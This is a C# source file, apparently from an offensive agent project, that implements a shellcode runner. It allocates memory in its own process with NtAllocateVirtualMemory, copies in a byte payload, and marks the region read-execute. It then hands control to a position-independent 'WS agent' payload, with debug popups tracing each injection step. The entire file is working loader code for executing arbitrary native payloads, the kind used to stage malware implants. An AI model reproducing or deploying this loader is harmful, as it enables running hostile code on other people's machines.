using System;
using System.Runtime.InteropServices;

namespace CSharpAgent
{
    internal static class ShellcodeRunner
    {
        private const uint CommitReserve = 0x1000 | 0x2000;  // MEM_COMMIT | MEM_RESERVE
        private const uint PageReadWrite = 0x04;
        private const uint PageExecuteRead = 0x20;

        internal static void RunPayload(byte[] bytes)
        {
            // DIAGNOSTIC popups on every inject step ([inj n]): a crash inside a native call or
            // the payload kills the process WITHOUT unwinding — no managed catch, no
            // [exit] popup — so the LAST caption a vanished run showed names the exact killer.
            // Addresses print as hex (Diag.Hex); the NtAllocateVirtualMemory NTSTATUS is now
            // captured and shown instead of silently discarded.

            // ARM64 must be told apart from x64 at runtime (IntPtr.Size is 8 for both):
            // it decides the instruction-cache flush below.

            NtdllApi ntdll;
            if(!NtdllApi.TryCreateNtdll(out ntdll))
                throw new InvalidOperationException("Failed to create Ntdll instance");

            Kernel32 k32;
            if(!Kernel32.TryCreateKernel32(out k32))
                throw new InvalidOperationException("Failed to create Kernel32 instance");

            SYSTEM_INFO sysInfo = new SYSTEM_INFO();
            k32.GetNativeSystemInfo(ref sysInfo);
            bool isArm64 = sysInfo.wProcessorArchitecture == 12 && IntPtr.Size == 8;

#if DEBUG
            Diag.Show("[inj 1] arch", (isArm64 ? "ARM64" : IntPtr.Size == 8 ? "x86_64" : "i386") +
                " — " + bytes.Length + " payload bytes");
#endif
            IntPtr pMemory = IntPtr.Zero;
            UIntPtr regionSize = (UIntPtr)bytes.Length;

#if DEBUG
            Diag.Show("[inj 5] alloc", "virtual memory — commit+reserve " + bytes.Length + " bytes RW");
#endif
            var nt = ntdll.NtAllocateVirtualMemory(
                new IntPtr(-1),
                ref pMemory,
                IntPtr.Zero,
                ref regionSize,
                CommitReserve,
                PageReadWrite
            );
#if DEBUG
            Diag.Show("[inj 6] alloc result", "NTSTATUS 0x" + ((uint)nt).ToString("X8") +
                " — base " + Diag.Hex(pMemory) + ", region " + regionSize.ToUInt64() + " bytes");
#endif
            if (pMemory == IntPtr.Zero)
                throw new InvalidOperationException("memory allocation failed — NTSTATUS 0x" + ((uint)nt).ToString("X8"));

            Marshal.Copy(bytes, 0, pMemory, bytes.Length);

            // The payload is copied into writable memory and switched to read-only executable
            // before the first call, so it is never writable and executable at the same time.
            // This relies on the injected agent never writing to its own image.
            uint previousProtect;
            if (!k32.VirtualProtect(pMemory, regionSize, PageExecuteRead, out previousProtect))
                throw new InvalidOperationException("memory protection change failed — Win32 error " + Marshal.GetLastWin32Error());
#if DEBUG
            Diag.Show("[inj 6b] protect", "RW (0x" + previousProtect.ToString("X") + ") -> RX: the payload region is read-only executable");
#endif

            if (isArm64)
               k32.FlushInstructionCache(new IntPtr(-1), pMemory, (UIntPtr)bytes.Length);

#if DEBUG
            Diag.Show("[inj 7] staged", "payload copied — handoff ready");
#endif

            var entry = (EntryDelegate)Marshal.GetDelegateForFunctionPointer(pMemory, typeof(EntryDelegate));
#if DEBUG
            Diag.Show("[inj 8] entry", "CALLING the PIC agent at " + Diag.Hex(pMemory) +
                " — this thread is the WS agent's from now on; if the process VANISHES after " +
                "this line, the payload crashed natively (no managed catch can fire)");
#endif
            entry();
#if DEBUG
            Diag.Show("[inj 9] entry RETURNED", "unexpected — the PIC agent returned immediately " +
                "(early bail on this box?); the reply reports status 0 anyway");
#endif
        }
    }
}
